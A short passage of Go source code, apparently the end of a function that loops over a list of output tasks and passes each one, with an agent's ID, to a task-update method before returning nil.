	for _, task := range outTasks {
		Ts.TsTaskUpdate(agentData.Id, task)
	}

	return nil
}
